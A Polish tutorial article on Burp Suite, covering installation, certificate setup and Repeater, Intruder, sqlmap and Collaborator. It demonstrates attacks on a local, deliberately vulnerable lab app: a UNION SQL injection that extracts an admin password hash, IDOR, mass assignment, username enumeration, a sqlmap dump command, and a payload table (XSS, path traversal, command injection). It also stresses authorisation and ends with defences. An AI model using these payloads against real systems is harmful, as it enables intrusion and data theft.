---
title: "Burp Suite: co to jest, download i praktyczny poradnik"
description: "Burp Suite wyjaśniony krok po kroku: czym jest, czy jest za darmo, download, certyfikat i pierwsze przechwycone żądanie. Dalej Repeater, Intruder i ochrona."
image: /burp-suite-web-application-penetration-testing.webp
draft: false
date: 2027-01-01
categories:
  - web-hacking
subcategories:
  - recon
tags:
  - burp suite
  - web fuzzing
  - web hacking
  - Web Application Security
  - Web Penetration Testing
featured: true
slug: burp-suite
keyword: burp suite
ai_label: translated
---
**Burp Suite to program, który pokazuje i pozwala zmienić to, co przeglądarka wysyła do strony.** To podstawowe narzędzie każdego, kto szuka błędów w aplikacjach webowych. Tu zainstalujesz program, zatrzymasz pierwsze żądanie i nauczysz się znajdować SQL injection, IDOR i inne błędy, wysyłając przerobione żądania.

## Co to jest Burp Suite i do czego służy

Burp Suite to program do sprawdzania bezpieczeństwa stron, aplikacji webowych i API. Ustawia się **między przeglądarką a stroną**: widzisz każde żądanie, możesz je zatrzymać, zmienić i zobaczyć, jak odpowiada serwer. Taki program nazywa się **[proxy](/pl/artykuly/proxy/)**. Tworzy go PortSwigger.

![Burp Suite stoi między przeglądarką a stroną](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDQxNiIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtQcnplZ2zEhWRhcmthIHwgQnVycCBTdWl0ZSB8IFN0cm9uYSZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCBDZW5hOiAxMDAmcXVvdDssICZxdW90OzIgJmd0OyAzIHwgWm1pZW5pb25hIGNlbmE6IDEmcXVvdDssICZxdW90OzMgJmd0OyAyIHwgT2Rwb3dpZWTFuiBzZXJ3ZXJhJnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IE9kcG93aWVkxbogZG8gb2Rjenl0dSBsdWIgem1pYW55JnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjQxNiIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iNzUiIHgyPSIxMDEuMzMzIiB5Mj0iNDA0IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjI4MCIgeTE9Ijc1IiB4Mj0iMjgwIiB5Mj0iNDA0IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjQ1OC42NjciIHkxPSI3NSIgeDI9IjQ1OC42NjciIHkyPSI0MDQiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8cmVjdCB4PSIxMjIuNDI3IiB5PSI4OSIgd2lkdGg9IjEzNi40NzgiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMTkwLjY2NyIgeT0iMTExIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4xLiBDZW5hOiAxMDA8L3RleHQ+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSIxMzgiIHgyPSIyNzYiIHkyPSIxMzgiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjI2Mi41NzQiIHk9IjE2MiIgd2lkdGg9IjIxMy41MTgiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMzY5LjMzMyIgeT0iMTg0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4yLiBabWllbmlvbmEgY2VuYTogMTwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMjExIiB4Mj0iNDU0LjY2NyIgeTI9IjIxMSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjUyLjE3NCIgeT0iMjM1IiB3aWR0aD0iMjM0LjMxOSIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIzNjkuMzMzIiB5PSIyNTciIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjMuIE9kcG93aWVkxbogc2Vyd2VyYTwvdGV4dD4KICA8bGluZSB4MT0iNDU4LjY2NyIgeTE9IjI4NCIgeDI9IjI4NCIgeTI9IjI4NCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iNDguNjYxNyIgeT0iMzA4IiB3aWR0aD0iMjg0LjAxIiBoZWlnaHQ9IjU4IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjMzMCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+NC4gT2Rwb3dpZWTFuiBkbyBvZGN6eXR1IGx1YjwvdGV4dD4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIzNTMiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPnptaWFueTwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMzgwIiB4Mj0iMTA1LjMzMyIgeTI9IjM4MCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjAiIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMTAxLjMzMyIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+UHJ6ZWdsxIVkYXJrYTwvdGV4dD4KICA8cmVjdCB4PSIxOTguNjY3IiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+QnVycCBTdWl0ZTwvdGV4dD4KICA8cmVjdCB4PSIzNzcuMzMzIiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjQ1OC42NjciIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPlN0cm9uYTwvdGV4dD4KPC9zdmc+Cg==)

Narzędzie przydaje się, bo strona często ufa temu, co przychodzi z przeglądarki. Pole zablokowane na stronie nie jest zablokowane w żądaniu: w Burpie możesz je zmienić i sprawdzić, czy serwer naprawdę to kontroluje.

| Narzędzie | Co robi |
| --- | --- |
| **Proxy** | Zatrzymuje, pokazuje i zapisuje żądania |
| **Repeater** | Wysyła ponownie żądanie zmienione ręcznie |
| **Intruder** | Automatycznie testuje listę wartości |
| **Decoder** | Koduje i dekoduje Base64, URL i inne formaty |
| **Comparer** | Pokazuje różnice między dwiema odpowiedziami |
| **Sequencer** | Sprawdza, czy tokeny są przewidywalne |
| **Scanner** | Samodzielnie szuka podatności (w wersji płatnej) |

## Czy Burp Suite jest za darmo? Community i Professional

**Burp Suite Community jest darmowa** i wystarcza, by się uczyć i testować ręcznie. Wersja **Professional** kosztuje 499 dolarów (według oficjalnej strony z 1 stycznia 2027). Subskrypcja jest imienna i istnieje darmowy okres próbny.

| Funkcja | Community | Professional |
| --- | --- | --- |
| Proxy, Repeater, Decoder, Comparer | Tak | Tak |
| Intruder | Wersja demonstracyjna | Pełny |
| Zapis projektu | Nie | Tak |
| Automatyczny skaner | Nie | Tak |
| Collaborator do wykrywania ślepych podatności | Nie | Tak |
| Wyszukiwanie w całym projekcie | Nie | Tak |
| Rozszerzenia | Prawie wszystkie | Wszystkie |

Wybierz Professional, jeśli pracujesz dla klientów: zapis projektu i Collaborator oszczędzają godziny. Jest też **Burp Suite DAST**, przeznaczony dla firm, które sprawdzają automatycznie wiele stron.

### Klucz licencji Burp Suite Professional i cracki

Klucz licencji dostajesz z subskrypcją lub z okresem próbnym. Wersje „crack” z GitHuba i forów to zły pomysł: Burp przepuszcza przez siebie hasła, ciasteczka i dane klientów, a zmodyfikowany program może je skopiować.

## Pobieranie i instalacja Burp Suite

Pobierz go ze strony **portswigger.net**. Potrzebujesz systemu 64-bitowego i co najmniej 4 GB RAM, najlepiej 16 przy dużych projektach.

| System | Co zrobić |
| --- | --- |
| Windows | Pobierz instalator, uruchom go i przejdź przez kroki |
| Mac | Wybierz Intel albo Apple Silicon. Plik JAR na Apple Silicon nie działa |
| Linux | Pobierz instalator dla swojego komputera, Intel lub ARM |
| Kali Linux | Zainstaluj pakiet `burpsuite` |

Na Kali:

```bash
sudo apt update
sudo apt install burpsuite
burpsuite
```

Przy pierwszym uruchomieniu wybierz projekt tymczasowy, zostaw proponowane ustawienia i kliknij **Start Burp**.

## Jak używać Burp Suite: pierwsze żądanie

Na początek nie musisz nic konfigurować: Burp ma **gotową przeglądarkę**.

1. Otwórz **Proxy → Intercept** i kliknij **Open Browser**.
2. Wejdź na stronę testową, którą masz prawo sprawdzać.
3. Włącz **Intercept on** i przeładuj stronę: żądanie zatrzyma się w Burpie.
4. Zmień wartość i kliknij **Forward**, żeby je wysłać, albo **Drop**, żeby je odrzucić.
5. Wróć do **Intercept off** i przeglądaj normalnie.

Zwykle będziesz pracować z wyłączonym przechwytywaniem. Wszystko i tak zostaje w **Proxy → HTTP history**: korzystaj z każdej funkcji strony jak zwykły użytkownik, a potem spokojnie przeczytaj żądania.

### Ustaw zakres przed testami

**Scope** to lista stron, które możesz testować. Kliknij żądanie prawym przyciskiem myszy i wybierz **Add to scope**, potem przefiltruj historię, by widzieć tylko te strony. Dzięki temu nie wyślesz przez pomyłkę ataku na zewnętrzną usługę, na przykład płatności.

## Certyfikat Burp Suite dla Firefoxa i Androida

Z przeglądarką Burpa ten krok pomijasz. Potrzebny jest tylko wtedy, gdy używasz innej przeglądarki albo telefonu: bez certyfikatu Burpa strony HTTPS zwracają błąd.

**Firefox:**

1. W ustawieniach sieci wpisz proxy `127.0.0.1:8080`, także dla HTTPS.
2. Przy uruchomionym Burpie wejdź na `http://burpsuite` i pobierz **CA Certificate**.
3. Wyszukaj w ustawieniach **Certyfikaty**, kliknij **Wyświetl certyfikaty**, otwórz kartę **Organy certyfikacji** i wybierz **Importuj**.
4. Zaznacz **Zaufaj temu organowi certyfikacji przy identyfikacji witryn internetowych** i zrestartuj Firefoxa.

**Android:** w Burpie utwórz listener dostępny z sieci, potem w Wi-Fi telefonu ustaw jako proxy adres IP komputera. Wyeksportuj certyfikat w formacie DER, z rozszerzeniem `.der`, i zainstaluj go. Od **Androida 7** wiele aplikacji nie akceptuje certyfikatów dodanych przez użytkownika, a niektóre kroki wymagają telefonu testowego z uprawnieniami root.

> Używaj osobnego profilu przeglądarki i usuń certyfikat, gdy skończysz. Ktoś, kto ma klucz prywatny twojego Burpa, mógłby czytać twój ruch.

## Repeater: szukanie błędów ręcznie

Repeater to narzędzie, którego użyjesz najczęściej. Z historii naciśnij **Ctrl+R**, zmień jedną rzecz, kliknij **Send** i porównaj odpowiedź. Przykłady pochodzą z lokalnej aplikacji testowej, celowo podatnej.

### SQL injection

Apostrof po liczbie psuje zapytanie, czyli pytanie, jakie strona zadaje bazie danych:

```http
GET /product?id=1' HTTP/1.1
Host: 127.0.0.1:8099
```

```text
HTTP/1.0 500 Internal Server Error

OperationalError: unrecognized token: "'"
```

Błąd mówi, że tekst trafia do bazy bez kontroli. Po `1 ORDER BY 4--` pojawia się inny błąd, więc kolumn są trzy. Teraz można pytać o dane z innej tabeli:

```http
GET /product?id=0%20UNION%20SELECT%20NULL,username,password%20FROM%20users-- HTTP/1.1
Host: 127.0.0.1:8099
```

```text
HTTP/1.0 200 OK

admin: 5f4dcc3b5aa765d61d8327deb882cf99
```

W odpowiedzi widać użytkownika admin i hash jego hasła. W prawdziwym teście zatrzymaj się, gdy masz dowód: nie trzeba ściągać wszystkich użytkowników.

### IDOR: zobaczyć dane kogoś innego

Alice ma zamówienie 101. Zmień numer na 102 i zachowaj jej sesję:

```http
GET /api/orders/102 HTTP/1.1
Host: 127.0.0.1:8099
```

```text
{"id": 102, "owner": "bob", "total": 9}
```

Serwer pokazał zamówienie Boba. Ten błąd nazywa się **IDOR**: strona sprawdza, kim jesteś, ale nie sprawdza, czy ten obiekt należy do ciebie. Zawsze testuj na dwóch własnych kontach.

### Mass assignment: zostać adminem dzięki dodatkowemu polu

Strona pozwala zmienić tylko imię. Dopisz ręcznie pole roli:

```http
POST /api/me HTTP/1.1
Host: 127.0.0.1:8099
Content-Type: application/json

{"name":"alice","role":"admin"}
```

```text
{"name": "alice", "role": "admin"}
```

Serwer zapisał wszystko, co dostał. Nazwy pól szukaj w innych odpowiedziach API: często są już tam podane.

### Inne payloady do wypróbowania w Repeaterze

| Błąd | Co wysłać | Sygnał |
| --- | --- | --- |
| XSS | `<img src=x onerror=alert(1)>` | Wraca bez zmian na stronie i przeglądarka go wykonuje |
| Path traversal | `../../../../etc/hostname` | Widzisz zawartość pliku |
| Wstrzyknięcie poleceń | `127.0.0.1;id` | Pojawia się nazwa użytkownika serwera |
| CSRF | To samo żądanie bez tokena | Nadal zostaje zaakceptowane |
| Kontrola dostępu | To samo żądanie bez ciasteczka | Mimo to dostajesz dane |

W adresie pamiętaj o kodowaniu spacji i znaków specjalnych: zaznacz tekst i naciśnij **Ctrl+U**.

## Intruder: testowanie listy wartości

Intruder powtarza to samo żądanie, zmieniając jedno miejsce oznaczone `§`. Wyślij mu żądanie przez **Ctrl+I**.

| Rodzaj ataku | Jak działa | Kiedy użyć |
| --- | --- | --- |
| **Sniper** | Jedna lista, jedno miejsce naraz | Szukanie ID, plików, parametrów |
| **Battering ram** | Ta sama wartość we wszystkich miejscach | Nazwa użytkownika powtórzona dwa razy |
| **Pitchfork** | Kilka list przetwarzanych równolegle | Znane pary użytkownik i hasło |
| **Cluster bomb** | Wszystkie kombinacje | Przy krótkich listach, bo liczba prób rośnie lawinowo |

Przykład: sprawdzić, którzy użytkownicy istnieją. Zmieniane miejsce to nazwa użytkownika:

```http
POST /login HTTP/1.1
Host: 127.0.0.1:8099
Content-Type: application/x-www-form-urlencoded

username=§admin§&password=x
```

W laboratorium dla prawdziwego użytkownika pojawia się `Wrong password`, dla wymyślonego `User not found`. Uwaga: tutaj status i długość są **takie same**, 200 i 14. Kto sortuje tylko po długości, nic nie zobaczy, więc użyj **Grep - Match** na tekście błędu.

W Community Intruder działa wolniej. Przy długich listach użyj ffuf. I zanim zaczniesz testować hasła, sprawdź blokowanie kont: kilka prób może zablokować prawdziwych użytkowników.

## Burp Suite i sqlmap razem

Gdy Repeater podsunie podejrzenie, zapisz żądanie do pliku przez **Copy to file** i przekaż je do sqlmap. Zapisany plik zawiera też ciasteczka i nagłówki:

```bash
sqlmap -r request.txt -p id --batch --dump -T users
```

W laboratorium wyciągnął tabelę `users`, ale też wywołał 39 błędów na serwerze. Na stronie produkcyjnej najpierw zapytaj o zgodę i ogranicz test do podejrzanego parametru.

## Collaborator: błędy bez widocznej odpowiedzi

Czasem serwer wykonuje twój payload, ale nic nie pokazuje. **Collaborator**, tylko w Professional, daje unikalny adres. Wstawiasz go do żądania przez **Insert Collaborator payload**: jeśli serwer się z nim połączy, masz dowód.

Jest przydatny przy SSRF (serwer odwiedza adres wybrany przez ciebie), XXE i ślepym wstrzyknięciu poleceń. Samo zapytanie DNS jednak nie wystarcza: może pochodzić od antywirusa albo filtra. Sprawdź, kto się połączył i jakim protokołem.

## Rozszerzenia Burp Suite do zainstalowania

Znajdziesz je w **Extensions → BApp Store**. Te działają także w Community:

| Rozszerzenie | Do czego służy |
| --- | --- |
| **Autorize** | Powtarza każde żądanie jako użytkownik o niższych uprawnieniach |
| **Param Miner** | Szuka ukrytych parametrów |
| **JWT Editor** | Czyta i zmienia tokeny JWT |
| **Turbo Intruder** | Wysyła bardzo dużo żądań, przydatne przy race condition |
| **Logger++** | Zapisuje i filtruje żądania wszystkich narzędzi |

Zacznij od Autorize: błędy w uprawnieniach są częste, a żaden skaner ich dobrze nie rozumie.

## Scanner Burp Suite Professional

W **Dashboard → New scan** wpisz adres i wybierz tryb. **Lightweight** trwa najwyżej 15 minut i jest dobrym początkiem. Scanner wysyła prawdziwe dane do formularzy: może utworzyć zamówienia, wysłać e-maile albo usunąć treści. Wyklucz takie strony i sprawdź ręcznie każdy wynik.

## Jak się bronić przed tymi atakami

Blokowanie Burpa nic nie daje: zmienia się tylko narzędzie. Liczy się to, co robi serwer.

- **Sprawdzaj wszystko na serwerze**: cena, rola i właściciel nigdy nie powinny pochodzić z przeglądarki.
- **Używaj zapytań parametryzowanych** przeciwko SQL injection i pokazuj użytkownikom ogólne komunikaty o błędach.
- **Akceptuj tylko przewidziane pola**: dodatkowe pole trzeba odrzucić.
- **Zwracaj tę samą odpowiedź** dla nieistniejącego użytkownika i złego hasła.
- **Ogranicz liczbę prób** logowania i włącz weryfikację dwuetapową.

W logach szukaj wielu błędów 500 z jednego adresu, numerów zamówień pobieranych po kolei i apostrofów lub tagów HTML w parametrach. Samą nazwę programu w nagłówku łatwo podrobić.

## Typowe problemy z Burp Suite

| Problem | Przyczyna | Rozwiązanie |
| --- | --- | --- |
| Strona się nie ładuje | Przechwytywanie jest włączone | Kliknij Forward albo je wyłącz |
| Błąd certyfikatu | Brak certyfikatu Burpa | Zaimportuj go w karcie **Organy certyfikacji** |
| Brak żądań w historii | Przeglądarka nie używa proxy | Sprawdź adres i port albo użyj tego z Burpa |
| Port 8080 zajęty | Używa go inny program | Zmień port w ustawieniach Proxy |
| Aplikacja w telefonie nie działa | Akceptuje tylko swój certyfikat | Użyj wersji testowej aplikacji albo urządzenia laboratoryjnego |
| Burp jest wolny | Mało pamięci albo za dużo ruchu | Ustaw zakres i zamknij zbędne karty |

## Burp Suite czy OWASP ZAP: co wybrać

| Program | Wybierz go, jeśli |
| --- | --- |
| Burp Suite Community | Chcesz uczyć się testów ręcznych i mieć do dyspozycji sporo przewodników |
| Burp Suite Professional | Testujesz zawodowo |
| ZAP | Chcesz darmowego skanera open source |
| Caido | Szukasz nowszego i lżejszego proxy |

Początkującym radzę Burp Community: laboratoria i przewodniki prawie zawsze z niego korzystają. ZAP jest dobrym wyborem, gdy potrzebujesz skanera bez wydawania pieniędzy.

## Nauka Burp Suite: Academy i certyfikacja

**[Web Security Academy](https://portswigger.net/web-security)** PortSwigger jest darmowa i oferuje praktyczne laboratoria w przeglądarce. Zacznij od SQL injection, kontroli dostępu i XSS: wystarczą Proxy i Repeater.

Certyfikat nazywa się **Burp Suite Certified Practitioner (BSCP)**. Jest ważny pięć lat, a do egzaminu potrzebna jest aktywna subskrypcja Professional.

## Najczęściej zadawane pytania

**Czy używanie Burp Suite jest legalne?** Tak. Nielegalne jest używanie go na cudzych stronach bez pisemnej zgody. Ćwicz w darmowych laboratoriach.

**Czy Burp Suite to skaner podatności?** Tak, ale tylko w Professional. W Community błędy znajdujesz ręcznie.

**Czy Burp Suite jest nadal używany?** Tak, to jedno z najczęściej używanych narzędzi w testach aplikacji webowych, a program jest regularnie aktualizowany.

**Jakie są ograniczenia Burp Suite?** Community nie zapisuje projektów, Professional jest płatna, a żadna z wersji sama nie rozumie logiki twojej strony.

**Czy Burp Suite działa online?** Nie, to program do zainstalowania na komputerze.

## Źródła

- [PortSwigger: wersje i cena Burp Suite](https://portswigger.net/burp/pro)
- [PortSwigger Docs: instalacja Burp Suite](https://portswigger.net/burp/documentation/desktop/getting-started/system-requirements)
- [PortSwigger Docs: certyfikat proxy](https://portswigger.net/burp/documentation/desktop/external-browser-config/certificate)
